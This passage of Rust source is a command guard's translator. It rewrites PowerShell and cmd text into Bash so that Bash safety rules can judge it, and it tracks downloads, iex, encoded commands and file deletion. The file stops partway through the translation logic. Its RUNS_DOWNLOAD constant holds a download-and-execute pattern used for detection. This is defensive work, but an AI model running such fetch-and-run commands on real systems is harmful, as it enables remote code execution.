//! Reads the text of PowerShell and of `cmd`, and gives a Bash text that starts the same programs with
//! the same words. The guard has one set of rules, for Bash; so each of them holds here without a twin.
//!
//! It is a reader of slips, not of intent. It follows words, quotes, pipes, blocks, loops, a variable
//! with a plain value, and a text that `iex`, `powershell -Command`, `-EncodedCommand`, `cmd /c` or
//! `bash -c` runs. It does not know what a program or a script file prints or does, the value of any
//! other expression, a module or a function that has the name of a cmdlet, a splatted table, drives
//! such as `HKLM:`, or another computer. Every block counts as run, whatever the condition says.
//! A text that it cannot read is judged by its words (`Reader::by_words`).
use crate::{
    shell_read::SHELLS,
    windows_path::{program, quoted},
};
use std::collections::HashMap;

/// How deep a text can stand in a text, and a bracket in brackets.
const TEXTS: usize = 5;
const BRACKETS: usize = 40;
/// The longest value of a variable that the reader keeps.
const VALUE: usize = 1 << 16;
/// The name of a variable whose value is not known stands between these two in a word.
const OPEN: char = '\u{1}';
const CLOSE: char = '\u{2}';
/// Bash runs what a download gives. The rule for it looks for these words.
const RUNS_DOWNLOAD: &str = "bash -c \"$(curl -)\"";

/// The Bash text for a PowerShell command.
pub fn as_bash(command: &str) -> String {
    power(command, 0)
}

/// The Bash text for what a program of the Bash of Git runs, when this program is another shell.
pub fn started_shell(name: &str, args: &[String]) -> Option<String> {
    let name = program(name);
    if !["powershell", "pwsh", "cmd"].contains(&name.as_str()) {
        return None;
    }
    let args = args.iter().map(|word| Value::word(word.clone())).collect();
    let mut reader = Reader::new("", 0);
    let (text, _) = reader.start(&name, args, None);
    reader.say(text);
    Some(reader.lines.join("\n"))
}

fn power(text: &str, depth: usize) -> String {
    let mut reader = Reader::new(text, depth);
    if depth > TEXTS {
        return String::new();
    }
    if reader.script(None).is_none() {
        reader.lines.clear();
        reader.by_words(text);
    }
    reader.lines.join("\n")
}

/// What an expression, an argument or a pipe gives, as far as the text shows it.
#[derive(Clone, Default)]
struct Value {
    words: Vec<String>,
    /// A filter chose, so not all that a pattern in the words names.
    some: bool,
    /// It comes from the network.
    download: bool,
    /// A text that runs when it is called: `[scriptblock]::Create(...)`.
    code: bool,
    /// A block, whose commands are read already.
    block: bool,
    /// One of several things, in a loop.
    item: bool,
}

impl Value {
    fn word(word: String) -> Self {
        Self {
            words: vec![word],
            ..Self::default()
        }
    }
    fn named(name: &str) -> Self {
        let plain = |c: char| if c.is_ascii_alphanumeric() { c } else { '_' };
        let name: String = name.chars().map(plain).collect();
        Self::word(format!("{OPEN}{name}{CLOSE}"))
    }
    /// Something that this reader does not follow.
    fn unknown(self) -> Self {
        Self {
            words: Self::named("_value").words,
            code: false,
            block: false,
            ..self
        }
    }
    fn joined(&self) -> String {
        self.words.join(" ")
    }
}

/// The text of a word for a shell that reads it again.
fn again(word: &str) -> String {
    word.replace(OPEN, "$").replace(CLOSE, "")
}

/// The word in the text for Bash.
fn bash(word: &str) -> String {
    if !word.contains(OPEN) {
        return quoted(word);
    }
    let mut out = String::from("\"");
    for c in word.chars() {
        match c {
            OPEN => out.push('$'),
            CLOSE => (),
            '"' | '\\' | '$' | '`' => out.extend(['\\', c]),
            c => out.push(c),
        }
    }
    out + "\""
}

/// A path with `/`. PowerShell writes `.\build` or `$PWD\build` where Bash writes `build`.
fn path(word: &str) -> String {
    let word = word.replace('\\', "/");
    let here = word
        .strip_prefix("\u{1}PWD\u{2}")
        .filter(|v| v.is_empty() || v.starts_with('/'));
    let word = here.map_or(word.clone(), |below| format!(".{below}"));
    let mut rest = &*word;
    while let Some(below) = rest.strip_prefix("./") {
        rest = below.trim_start_matches('/');
    }
    if rest.is_empty() && !word.is_empty() {
        ".".into()
    } else {
        rest.into()
    }
}

/// A word such as `Env:X` or `HKCU:\x` names no file.
fn is_file(word: &str) -> bool {
    word.split_once(':').is_none_or(|(drive, rest)| {
        drive.len() < 2
            || rest.starts_with(':') && !drive.eq_ignore_ascii_case("registry")
            || !drive.chars().all(|c| c.is_ascii_alphanumeric())
    })
}

/// A path that does not plainly lie in the folder of the command.
fn is_away(path: &str) -> bool {
    path.starts_with(['/', '~', OPEN])
        || path.split('/').any(|v| v == "..")
        || path.as_bytes().get(1) == Some(&b':')
}

fn cmdlet(name: &str) -> &str {
    match name {
        "rm" | "del" | "erase" | "ri" | "rd" | "rmdir" => "remove-item",
        "cd" | "chdir" | "sl" => "set-location",
        "pushd" => "push-location",
        "popd" => "pop-location",
        "gci" | "dir" | "ls" => "get-childitem",
        "gi" => "get-item",
        "rvpa" => "resolve-path",
        "gl" | "pwd" => "get-location",
        "gc" | "cat" | "type" => "get-content",
        "cp" | "copy" | "cpi" => "copy-item",
        "mv" | "move" | "mi" => "move-item",
        "ren" | "rni" => "rename-item",
        "sc" => "set-content",
        "ac" => "add-content",
        "clc" => "clear-content",
        "tee" => "tee-object",
        "echo" | "write" => "write-output",
        "sls" => "select-string",
        "iwr" | "irm" | "curl" | "wget" | "invoke-restmethod" => "invoke-webrequest",
        "iex" => "invoke-expression",
        "saps" | "start" => "start-process",
        "%" | "foreach" => "foreach-object",
        "?" | "where" => "where-object",
        "select" => "select-object",
        "sort" => "sort-object",
        name => name,
    }
}

/// The parameters by which the reader has to tell a path from another word; `!` marks a switch. A
/// shortened name takes the first one that fits.
const FILES: &str = "path recurse! force! literalpath filepath destination newname filter include exclude \
    file! directory! hidden! name! stream credential depth itemtype type target value \
    inputobject encoding nonewline! append! noclobber! width raw! wait! tail totalcount head \
    first last readcount delimiter passthru! pattern simplematch! quiet! context \
    casesensitive! allmatches! notmatch! list! stackname childpath additionalchildpath \
    resolve! command";
const PROCESS: &str = "filepath argumentlist args verb workingdirectory wait! passthru! nonewwindow! \
    windowstyle redirectstandardoutput redirectstandarderror redirectstandardinput \
    credential";
const COMMON: &str = "whatif! wi! confirm! cf! verbose! debug! erroraction ea warningaction wa \
    informationaction infa progressaction errorvariable ev warningvariable wv outvariable ov \
    outbuffer ob pipelinevariable pv";

/// The words of a cmdlet, each under its parameter; a free word has the name "".
struct Bound {
    words: Vec<(&'static str, Value)>,
    switches: Vec<&'static str>,
    /// Options that the cmdlet does not have, such as `-rf`.
    others: Vec<String>,
}

impl Bound {
    fn new(args: Vec<Value>, names: &'static str) -> Self {
        let mut bound = Self {
            words: Vec::new(),
            switches: Vec::new(),
            others: Vec::new(),
        };
        let mut args = args.into_iter();
        while let Some(mut value) = args.next() {
            let option = value.words.first().and_then(|word| word.strip_prefix('-'));
            let Some(option) = option.filter(|v| v.starts_with(|c: char| c.is_ascii_alphabetic()))
            else {
                bound.words.push(("", value));
                continue;
            };
            let (key, own) = option.split_once(':').unwrap_or((option, ""));
            let key = key.to_ascii_lowercase();
            let fits = |names: &'static str, whole: bool| {
                names.split_whitespace().find(|name| {
                    let name = name.trim_end_matches('!');
                    name == key || !whole && name.starts_with(&key)
                })
            };
            let name = fits(names, true)
                .or_else(|| fits(COMMON, true))
                .or_else(|| fits(names, false))
                .or_else(|| fits(COMMON, false));
            match name.map(|name| (name, name.strip_suffix('!'))) {
                None => bound.others.push(key),
                Some((_, Some(switch))) => {
                    if own.eq_ignore_ascii_case("$false") {
                        bound.switches.retain(|v| *v != switch);
                    } else {
                        bound.switches.push(switch);
                    }
                }
                Some((name, None)) => {
                    if own.is_empty() {
                        // `-Path a` and `-Path: a`
                        value.words.remove(0);
                        if value.words.is_empty() {
                            value = args.next().unwrap_or_default();
                        }
                    } else {
                        value.words[0] = own.to_owned();
                    }
                    bound.words.push((name, value));
                }
            }
        }
        bound
    }

    fn has(&self, switch: &str) -> bool {
        self.switches.contains(&switch)
    }

    /// The words under these names, in their order.
    fn under(&self, names: &[&str]) -> Vec<String> {
        let own = self.words.iter().filter(|(name, _)| names.contains(name));
        own.flat_map(|(_, value)| value.words.clone()).collect()
    }
}

struct Reader {
    chars: Vec<char>,
    at: usize,
    lines: Vec<String>,
    /// The variables with a value that the text shows, in small letters.
    names: HashMap<String, Value>,
    /// For each `Push-Location` the way back.
    back: Vec<String>,
    /// How deep this text stands in other texts, and the reader in brackets.
    text: usize,
    brackets: usize,
}

impl Reader {
    fn new(text: &str, depth: usize) -> Self {
        let one = |c| match c {
            '\u{2018}'..='\u{201b}' => '\'',
            '\u{201c}'..='\u{201e}' => '"',
            '\u{2013}'..='\u{2015}' => '-',
            '\u{a0}' | OPEN | CLOSE => ' ',
            c => c,
        };
        Self {
            chars: text.replace("\r\n", "\n").chars().map(one).collect(),
            at: 0,
            lines: Vec::new(),
            names: HashMap::new(),
            back: Vec::new(),
            text: depth,
            brackets: 0,
        }
    }

    fn say(&mut self, line: String) {
        if !line.is_empty() {
            self.lines.push(line);
        }
    }

    fn peek(&self) -> Option<char> {
        self.ahead(0)
    }
    fn ahead(&self, by: usize) -> Option<char> {
        self.chars.get(self.at + by).copied()
    }
    fn next_is(&self, text: &str) -> bool {
        text.chars()
            .enumerate()
            .all(|(i, c)| self.ahead(i) == Some(c))
    }
    fn takes(&mut self, text: &str) -> bool {
        let found = self.next_is(text);
        if found {
            self.at += text.chars().count();
        }
        found
    }
    fn until(&mut self, ends: impl Fn(char) -> bool) -> String {
        let from = self.at;
        while self.peek().is_some_and(|c| !ends(c)) {
            self.at += 1;
        }
        self.chars
            .get(from..self.at)
            .unwrap_or(&[])
            .iter()
            .collect()
    }
    fn name(&mut self) -> String {
        self.until(|c| !c.is_alphanumeric() && c != '_')
    }

    /// Spaces, comments and a broken line.
    fn gap(&mut self) {
        loop {
            if self.next_is("<#") {
                while self.peek().is_some() && !self.takes("#>") {
                    self.at += 1;
                }
            } else if self.peek() == Some('#') {
                self.until(|c| c == '\n');
            } else if self.peek().is_some_and(|c| c.is_whitespace() && c != '\n') {
                self.at += 1;
            } else if !self.takes("`\n") {
                return;
            }
        }
    }
    fn gap_and_lines(&mut self) {
        loop {
            self.gap();
            if !matches!(self.peek(), Some('\n' | ';')) {
                return;
            }
            self.at += 1;
        }
    }

    /// The statements up to the bracket `end`, or to the end of the text.
    fn script(&mut self, end: Option<char>) -> Option<Value> {
        let mut last = Value::default();
        loop {
            self.gap_and_lines();
            match self.peek() {
                None if end.is_none() => break,
                found if found.is_some() && found == end => {
                    self.at += 1;
                    break;
                }
                None | Some(')' | '}' | ']') => return None,
                Some(_) => {
                    let from = self.at;
                    last = self.statement()?;
                    if self.at == from {
                        return None;
                    }
                }
            }
        }
        Some(last)
    }

    fn statement(&mut self) -> Option<Value> {
        self.brackets += 1;
        let value = (self.brackets < BRACKETS).then(|| self.one_statement())?;
        self.brackets -= 1;
        value
    }
    fn one_statement(&mut self) -> Option<Value> {
        let from = self.at;
        let word = self.name().to_ascii_lowercase();
        let ends = self
            .peek()
            .is_none_or(|c| c.is_whitespace() || "({;}".contains(c));
        if ends {
            match &*word {
                // What stands in the brackets and in the blocks comes as the next statements.
                "if" | "elseif" | "switch" => {
                    for value in self.names.values_mut().filter(|value| value.item) {
                        value.some = true;
                    }
                    return Some(Value::default());
                }
                "else" | "while" | "until" | "do" | "for" | "try" | "catch" | "finally"
                | "begin" | "process" | "end" | "trap" | "return" | "throw" | "exit" | "param"
                | "default" => return Some(Value::default()),
                "function" | "filter" | "class" | "enum" => {
                    self.gap();
                    self.until(|c| c.is_whitespace() || "({;".contains(c));
                    return Some(Value::default());
                }
                "foreach" => {
                    self.gap();
                    if self.takes("(") {
                        self.gap();
                        if !self.takes("$") {
                            return None;
                        }
                        let name = self.name().to_lowercase();
                        self.gap();
                        if !self.name().eq_ignore_ascii_case("in") {
                            return None;
                        }
                        let mut value = self.pipeline()?;
                        self.gap_and_lines();
                        value.item = true;
                        self.names.insert(name, value);
                        return self.takes(")").then(Value::default);
                    }
                }
                _ => (),
            }
        }
        self.at = from;
        loop {
            let value = self.pipeline()?;
            self.gap();
            if self.takes("&&") || self.takes("||") {
                self.gap_and_lines();
                continue;
            }
            self.takes("&");
            return Some(value);
        }
    }

    fn pipeline(&mut self) -> Option<Value> {
        let mut parts = Vec::new();
        let mut flow = None;
        loop {
            self.gap();
            let (text, value) = self.element(flow)?;
            if !text.is_empty() {
                parts.push(text);
            }
            self.gap();
            if self.peek() != Some('|') || self.next_is("||") {
                self.say(parts.join(" | "));
                return Some(value);
            }
            self.at += 1;
            self.gap_and_lines();
            flow = Some(value);
        }
    }

    /// One part of a pipe: the text for Bash and what it hands on.
    fn element(&mut self, flow: Option<Value>) -> Option<(String, Value)> {
        let first = self.peek()?;
        let calls = first == '&' && self.ahead(1) != Some('&')
            || first == '.' && self.ahead(1).is_some_and(char::is_whitespace);
        let number = first.is_ascii_digit() && {
            let mut rest = self.chars[self.at..].iter();
            let after = rest.find(|c| !c.is_ascii_digit() && **c != '.');
            after.is_none_or(|c| !c.is_alphanumeric())
        };
        if !calls && (number || "$'\"(@[{,!+-".contains(first)) {
            let value = self.expression()?;
            self.gap();
            let piped = self.peek() == Some('|') && !self.next_is("||");
            let text = if piped && !value.words.is_empty() && !value.download {
                line("echo", &value.words)
            } else {
                String::new()
            };
            return Some((text, value));
        }
        if calls {
            self.at += 1;
            self.gap();
        }
        let mut name = self.argument()?;
        // `$_` in the blocks behind it
        let outer = flow.clone().map(|mut value| {
            value.item = true;
            let one = self.names.insert("_".into(), value.clone());
            (one, self.names.insert("psitem".into(), value))
        });
        let (args, files) = self.arguments()?;
        if let Some((one, item)) = outer {
            for (name, value) in [("_", one), ("psitem", item)] {
                match value {
                    Some(value) => self.names.insert(name.into(), value),
                    None => self.names.remove(name),
                };
            }
        }
        if name.block {
            return Some((String::new(), Value::default().unknown()));
        }
        let (mut text, value) = if name.code || name.download {
            name.code = false;
            self.start("iex", vec![name], None)
        } else {
            let word = name.words.first().cloned().unwrap_or_default();
            self.start(&word, args, flow)
        };
        for file in files {
            if text.is_empty() {
                text.push(':');
            }
            text = format!("{text} > {}", bash(&path(&file)));
        }
        Some((text, value))
    }

    fn at_end(&self) -> bool {
        self.peek()
            .is_none_or(|c| c.is_whitespace() || ";|&)}".contains(c))
    }

    /// The arguments of a command, and the files that it writes.
    fn arguments(&mut self) -> Option<(Vec<Value>, Vec<String>)> {
        let (mut args, mut files) = (Vec::new(), Vec::new());
        loop {
            self.gap();
            if self.at_end() {
                return Some((args, files));
            }
            if self.takes("--%") {
                let rest = self.until(|c| c == '\n' || c == '|');
                let words = rest.split_whitespace();
                args.extend(words.map(|word| Value::word(word.trim_matches('"').into())));
                continue;
            }
            let numbered = self.peek().is_some_and(|c| c.is_ascii_digit() || c == '*');
            let sign = self.at + usize::from(numbered);
            if self.chars.get(sign) == Some(&'>') {
                self.at = sign;
                files.extend(self.redirection()?);
                continue;
            }
            if self.takes("<") {
                continue;
            }
            let from = self.at;
            let mut value = self.argument()?;
            loop {
                let here = self.at;
                self.gap();
                if !self.takes(",") {
                    self.at = here;
                    break;
                }
                self.gap_and_lines();
                let more = self.argument()?;
                value.words.extend(more.words);
                value.download |= more.download;
            }
            if self.at == from {
                return None;
            }
            args.push(value);
        }
    }

    fn redirection(&mut self) -> Option<Vec<String>> {
        while self.takes(">") {}
        if self.takes("&") {
            self.at += 1;
            return Some(Vec::new());
        }
        self.gap();
        let mut words = self.argument()?.words;
        words.retain(|word| !word.eq_ignore_ascii_case("nul"));
        Some(words)
    }

    /// One argument. A quote at its start ends it; behind a variable a path goes on.
    fn argument(&mut self) -> Option<Value> {
        let first = self.peek()?;
        let special = first == '@' && self.ahead(1).is_some_and(|c| "'\"({".contains(c));
        if special || "'\"({".contains(first) {
            return self.primary();
        }
        let mut whole = Value::default();
        let mut word = String::new();
        if first == '$' {
            whole = self.primary()?;
            if self.at_end() || self.peek().is_some_and(|c| ",({".contains(c)) {
                return Some(whole);
            }
            word = whole.joined();
        }
        while let Some(c) = self.peek() {
            match c {
                c if c.is_whitespace() || ";|&(){},<>".contains(c) => break,
                '\'' => word += &self.single()?,
                '"' => {
                    let value = self.double()?;
                    whole.download |= value.download;
                    word += &value.joined();
                }
                '$' => {
                    let value = self.variable()?;
                    whole.download |= value.download;
                    word += &value.joined();
                }
                '`' => {
                    self.at += 1;
                    if self.peek() == Some('\n') {
                        self.at -= 1;
                        break;
                    }
                    word.extend(self.peek());
                    self.at += 1;
                }
                c => {
                    word.push(c);
                    self.at += 1;
                }
            }
        }
        whole.words = vec![word];
        Some(whole)
    }

    fn single(&mut self) -> Option<String> {
        self.at += 1;
        let mut text = String::new();
        loop {
            text += &self.until(|c| c == '\'');
            self.peek()?;
            self.at += 1;
            if !self.takes("'") {
                return Some(text);
            }
            text.push('\'');
        }
    }

    fn double(&mut self) -> Option<Value> {
        self.at += 1;
        self.expanded(|reader| {
            let ends = reader.peek() == Some('"') && reader.ahead(1) != Some('"');
            reader.at += usize::from(ends);
            ends
        })
    }

    /// A text with variables in it, up to its end.
    fn expanded(&mut self, ends: impl Fn(&mut Self) -> bool) -> Option<Value> {
        let mut value = Value::default();
        let mut text = String::new();
        while !ends(self) {
            match self.peek()? {
                '`' => {
                    self.at += 1;
                    text.push(match self.peek()? {
                        'n' => '\n',
                        't' => '\t',
                        c => c,
                    });
                    self.at += 1;
                }
                '$' => {
                    let inner = self.variable()?;
                    value.download |= inner.download;
                    text += &inner.joined();
                }
                '"' if self.next_is("\"\"") => {
                    text.push('"');
                    self.at += 2;
                }
                c => {
                    text.push(c);
                    self.at += 1;
                }
            }
        }
        value.words = vec![text];
        Some(value)
    }

    /// `$name`, `${name}`, `$env:name` or `$(...)`.
    fn variable(&mut self) -> Option<Value> {
        self.at += 1;
        if self.takes("(") {
            return self.script(Some(')'));
        }
        if self.takes("{") {
            let name = self.until(|c| c == '}');
            self.peek()?;
            self.at += 1;
            return Some(self.value(&name));
        }
        if self.peek().is_some_and(|c| "?$^".contains(c)) {
            self.at += 1;
            return Some(Value::default().unknown());
        }
        let mut name = self.name();
        let more = self
            .ahead(1)
            .is_some_and(|c| c.is_alphanumeric() || c == '_');
        if !name.is_empty() && self.peek() == Some(':') && more {
            self.at += 1;
            name = format!("{name}:{}", self.name());
        }
        Some(if name.is_empty() {
            Value::word("$".into())
        } else {
            self.value(&name)
        })
    }

    fn value(&self, name: &str) -> Value {
        let name = name.to_lowercase();
        let name = ["script:", "global:", "local:", "private:", "using:"]
            .iter()
            .find_map(|scope| name.strip_prefix(scope))
            .unwrap_or(&name);
        if let Some(value) = self.names.get(name) {
            return value.clone();
        }
        match name {
            "home" | "env:home" | "env:userprofile" | "env:homepath" => Value::named("HOME"),
            "env:temp" | "env:tmp" | "env:tmpdir" => Value::named("TMPDIR"),
            "pwd" => Value::named("PWD"),
            "null" => Value::default(),
            "true" | "false" => Value::word(format!("${name}")),
            _ => match name.strip_prefix("env:") {
                Some(name) => Value::named(name),
                // Its name must not read as one of the environment: `$temp`.
                None => Value::named(&format!("_{name}")),
            },
        }
    }

    /// The smallest whole part of an expression, with its members: `$a.b`, `(...)[0]`, `'x'`.
    fn primary(&mut self) -> Option<Value> {
        let mut value = match self.peek()? {
            '\'' => Value::word(self.single()?),
            '"' => self.double()?,
            '$' => self.variable()?,
            '(' => {
                self.at += 1;
                self.script(Some(')'))?
            }
            '{' => {
                self.at += 1;
                self.script(Some('}'))?;
                return Some(Value {
                    block: true,
                    ..Value::default()
                });
            }
            '@' => return self.special(),
            '[' => match self.of_type()? {
                Some(value) => value,
                None => return Some(Value::default()),
            },
            _ => {
                let word = self.until(|c| !c.is_alphanumeric() && c != '_' && c != '.');
                self.at += usize::from(word.is_empty());
                return Some(Value::word(word));
            }
        };
        loop {
            let member = self.peek() == Some('.')
                && self.ahead(1).is_some_and(|c| c.is_alphabetic() || c == '_');
            if member || self.next_is("::") {
                self.at += if member { 1 } else { 2 };
                let name = self.name().to_lowercase();
                let args = self.inner()?;
                value = self.member(value, &name, args);
            } else if self.takes("[") {
                self.script(Some(']'))?;
            } else {
                return Some(value);
            }
        }
    }

    /// The arguments of a method, when there are some.
    fn inner(&mut self) -> Option<Option<Value>> {
        if self.takes("(") {
            self.script(Some(')')).map(Some)
        } else {
            Some(None)
        }
    }

    /// `@'...'@`, `@"..."@`, `@(...)`, `@{...}` or `@name`.
    fn special(&mut self) -> Option<Value> {
        self.at += 1;
        match self.peek()? {
            quote @ ('\'' | '"') => {
                self.at += 1;
                self.until(|c| c == '\n');
                self.peek()?;
                // The line break stands in front of the end, too, when the text is empty.
                let end = format!("\n{quote}@");
                if quote == '"' {
                    let mut value = self.expanded(|reader| reader.takes(&end))?;
                    value.words[0] = value.words[0].trim_start_matches('\n').into();
                    return Some(value);
                }
                let mut text = String::new();
                while !self.takes(&end) {
                    text.push(self.peek()?);
                    self.at += 1;
                }
                Some(Value::word(text.trim_start_matches('\n').into()))
            }
            '(' => {
                self.at += 1;
                self.script(Some(')'))
            }
            '{' => {
                self.at += 1;
                loop {
                    self.gap_and_lines();
                    if self.takes("}") {
                        return Some(Value::default().unknown());
                    }
                    self.until(|c| "=}\n".contains(c));
                    if self.takes("=") {
                        self.gap_and_lines();
                        self.statement()?;
                    }
                    self.peek()?;
                }
            }
            _ => {
                self.name();
                Some(Value::default().unknown())
            }
        }
    }

    /// `[type]::Member(...)`, or `None` inside for a cast such as `[string]`.
    fn of_type(&mut self) -> Option<Option<Value>> {
        self.at += 1;
        let mut open = 1;
        let mut name = String::new();
        while open > 0 {
            let c = self.peek()?;
            open += i32::from(c == '[') - i32::from(c == ']');
            name.push(c);
            self.at += 1;
        }
        if !self.takes("::") {
            return Some(None);
        }
        let name = name.trim_end_matches(']').trim().to_lowercase();
        let name = name.strip_prefix("system.").unwrap_or(&name);
        let member = self.name().to_lowercase();
        let args = self.inner()?.unwrap_or_default();
        Some(Some(match (name, &*member) {
            ("io.file" | "io.directory", "delete") => {
                self.remove(name.ends_with("directory"), false, args);
                Value::default()
            }
            ("microsoft.visualbasic.fileio.filesystem", "deletefile" | "deletedirectory") => {
                self.remove(member.ends_with("directory"), false, args);
                Value::default()
            }
            ("io.path", "combine") => Value {
                words: vec![args.words.join("/")],
                ..args
            },
            ("io.path", "getfullpath") => args,
            ("io.path", "gettemppath") => Value::named("TMPDIR"),
            ("environment", "getenvironmentvariable") => {
                self.value(&format!("env:{}", args.joined()))
            }
            ("environment", "getfolderpath")
                if args.joined().eq_ignore_ascii_case("userprofile") =>
            {
                Value::named("HOME")
            }
            ("scriptblock", "create") => Value { code: true, ..args },
            _ => args.unknown(),
        }))
    }

    fn member(&mut self, value: Value, name: &str, args: Option<Value>) -> Value {
        let args = args.unwrap_or_default();
        match name {
            "downloadstring" | "downloaddata" | "downloadfile" | "openread" | "getstringasync" => {
                self.say(line("curl", &args.words));
                Value {
                    download: name != "downloadfile",
                    ..Value::default()
                }
            }
            "delete" => {
                self.remove(true, false, value);
                Value::default()
            }
            "invoke" | "invokescript" | "invokereturnasis" if value.download || args.download => {
                self.say(RUNS_DOWNLOAD.into());
                Value::default()
            }
            "invoke" | "invokescript" | "invokereturnasis" if value.code => {
                let (text, value) = self.start("iex", vec![value], None);
                self.say(text);
                value
            }
            "fullname" | "path" | "name" | "pspath" | "providerpath" | "tostring" | "trim"
            | "content" | "result" => value,
            _ => value.unknown(),
        }
    }

    /// Values with operators, or `$name = ...`.
    fn expression(&mut self) -> Option<Value> {
        let mut value = Value::default();
        let mut targets: Vec<String> = Vec::new();
        // `,` and `+` build a value; behind any other operator it is not known.
        let mut joins = ' ';
        let mut lost = false;
        loop {
            self.gap();
            let Some(c) = self.peek().filter(|c| !"\n;)}]|&".contains(*c)) else {
                return Some(value);
            };
            match c {
                ',' => {
                    self.at += 1;
                    self.gap_and_lines();
                    joins = ',';
                }
                '=' => {
                    self.at += 1;
                    self.gap_and_lines();
                    let mut given = self.statement()?;
                    for name in targets {
                        if joins == '+' {
                            let mut before = self.value(&name);
                            before.words.extend(given.words);
                            before.download |= given.download;
                            given = before;
                        }
                        // A text that doubles itself would fill the memory.
                        let size: usize = given.words.iter().map(|v| v.len() + 1).sum();
                        if size > VALUE {
                            given = given.unknown();
                        }
                        self.names.insert(name, given.clone());
                    }
                    return Some(Value::default());
                }
                '+' => {
                    self.at += 1;
                    joins = '+';
                    self.gap();
                }
                '>' => {
                    let files = self.redirection()?;
                    for file in files {
                        self.say(format!(": > {}", bash(&path(&file))));
                    }
                }
                '$' | '\'' | '"' | '(' | '@' | '[' | '{' => {
                    let from = self.at;
                    let next = self.primary()?;
                    let text: String = self.chars[from..self.at].iter().collect();
                    let plain = |c: char| c.is_alphanumeric() || "_:{}".contains(c);
                    if let Some(name) = text.strip_prefix('$').filter(|v| v.chars().all(plain)) {
                        targets.push(name.trim_matches(['{', '}']).to_lowercase());
                    }
                    if next.block {
                        return Some(next);
                    }
                    if c == '[' && next.words.is_empty() && !next.download {
                        continue;
                    }
                    value = joined(value, joins, next, lost);
                    joins = ' ';
                }
                c if c.is_alphanumeric() || c == '_' => {
                    let next = self.primary()?;
                    value = joined(value, joins, next, lost);
                    joins = ' ';
                }
                _ => {
                    self.at += 1;
                    if c == '-' {
                        self.name();
                    }
                    lost = true;
                    value = value.unknown();
                }
            }
        }
    }

    /// Says the `rm` for these files. Of files that a filter chose inside the project the guard
    /// knows as much as of `find -delete`.
    fn remove(&mut self, whole: bool, force: bool, files: Value) {
        let (text, _) = self.removal(whole, force, files);
        self.say(text);
    }
    fn removal(&mut self, whole: bool, force: bool, files: Value) -> (String, Value) {
        let mut words: Vec<_> = files.words.iter().filter(|v| is_file(v)).collect();
        words.retain(|word| !word.is_empty() && !word.starts_with("$true"));
        let words: Vec<_> = words.into_iter().map(|word| path(word)).collect();
        let (some, all): (Vec<_>, Vec<_>) = words
            .into_iter()
            .partition(|word| files.some && word.contains(['*', '?']) && !is_away(word));
        for word in some {
            self.say(format!("find {} -delete", bash(&word)));
        }
        let mut text = String::new();
        if !all.is_empty() {
            let flags = [(whole, "-r"), (force, "-f")];
            let flags = flags.iter().filter(|(on, _)| *on);
            let flags = flags.map(|(_, flag)| (*flag).to_owned());
            text = line("rm", &flags.chain(all).collect::<Vec<_>>());
        }
        (text, Value::default())
    }

    /// The Bash text for one program or cmdlet, and what it hands on.
    fn start(&mut self, name: &str, args: Vec<Value>, flow: Option<Value>) -> (String, Value) {
        let name = program(name);
        let unknown = || Value::default().unknown();
        let nothing = String::new;
        let given = flow.clone().unwrap_or_default();
        match cmdlet(&name) {
            "" => (nothing(), unknown()),
            "remove-item" => {
                let bound = Bound::new(args, FILES);
                if bound.has("whatif") || bound.has("wi") {
                    return (nothing(), Value::default());
                }
                let bash = |c: char| {
                    let mut own = bound.others.iter();
                    own.any(|v| v.contains(c) && v.chars().all(|c| "rfiv".contains(c)))
                };
                let words = bound.under(&["", "path", "literalpath"]);
                let chosen = ["filter", "include", "exclude"];
                let mut files = Value {
                    some: bound
                        .words
                        .iter()
                        .any(|(name, value)| value.some || chosen.contains(name)),
                    words,
                    ..Value::default()
                };
                if files.words.is_empty() {
                    files = given;
                }
                let whole = bound.has("recurse") || bash('r');
                self.removal(whole, bound.has("force") || bash('f'), files)
            }
            "set-location" | "push-location" => {
                let to = Bound::new(args, FILES).under(&["", "path", "literalpath"]);
                let to: Vec<_> = to.iter().map(|word| path(word)).collect();
                if cmdlet(&name) == "push-location" {
                    let parts = to.first().map_or(0, |to| to.split('/').count());
                    let away = to.first().is_none_or(|to| is_away(to));
                    self.back.push(if away {
                        String::new()
                    } else {
                        vec![".."; parts].join("/")
                    });
                }
                (line("cd", &to), Value::default())
            }
            "pop-location" => {
                let back = self.back.pop().filter(|back| !back.is_empty());
                (
                    back.map_or_else(nothing, |back| format!("cd {back}")),
                    Value::default(),
                )
            }
            "get-location" => (nothing(), Value::named("PWD")),
            "get-childitem" => {
                let bound = Bound::new(args, FILES);
                let mut folders = bound.under(&["", "path", "literalpath"]);
                if folders.is_empty() {
                    folders.push(".".into());
                }
                let folders: Vec<_> = folders.iter().map(|word| path(word)).collect();
                let text = line("ls", &folders);
                let filter = bound.under(&["filter"]).pop();
                let deep = bound.has("recurse") && filter.is_some();
                let below = filter.filter(|_| !deep).unwrap_or_else(|| "*".into());
                let inner = |folder: &String| match &**folder {
                    "." => below.clone(),
                    folder if folder.contains(['*', '?']) => folder.into(),
                    folder => format!("{}/{below}", folder.trim_end_matches('/')),
                };
                let some = deep || !bound.under(&["include", "exclude"]).is_empty();
                let value = Value {
                    words: folders.iter().map(inner).collect(),
                    some,
                    ..Value::default()
                };
                (text, value)
            }
            "get-item" | "resolve-path" | "convert-path" => {
                let words = Bound::new(args, FILES).under(&["", "path", "literalpath"]);
                let value = if words.is_empty() {
                    given
                } else {
                    Value {
                        words,
                        ..Value::default()
                    }
                };
                (nothing(), value)
            }
            "join-path" => {
                let names = ["", "path", "childpath", "additionalchildpath"];
                let words = Bound::new(args, FILES).under(&names);
                (nothing(), Value::word(words.join("/")))
            }
            // What they let through is a part of it, or it in another order.
            "where-object" | "select-object" => {
                let bound = Bound::new(args, "expandproperty property");
                let whole = bound
                    .words
                    .iter()
                    .any(|(name, _)| *name == "expandproperty");
                (
                    nothing(),
                    Value {
                        some: !whole,
                        ..given
                    },
                )
            }
            "foreach-object" | "sort-object" | "out-string" => (nothing(), given),
            "get-content" | "test-path" => self.with_files("cat", args, unknown()),
            "copy-item" => self.with_files("cp", args, unknown()),
            "move-item" | "rename-item" => self.with_files("mv", args, unknown()),
            "new-item" => self.with_files("touch", args, unknown()),
            "clear-content" => self.with_files("tee", args, unknown()),
            "set-content" | "add-content" | "out-file" | "tee-object" => {
                let bound = Bound::new(args, FILES);
                let mut words = bound.under(&["path", "literalpath", "filepath"]);
                if words.is_empty() {
                    let free = bound.words.iter().find(|(name, _)| name.is_empty());
                    words.extend(
                        free.map(|(_, value)| value.words.clone())
                            .unwrap_or_default(),
                    );
                }
                let words: Vec<_> = words.iter().map(|word| path(word)).collect();
                (line("tee", &words), given)
            }
            "select-string" => {
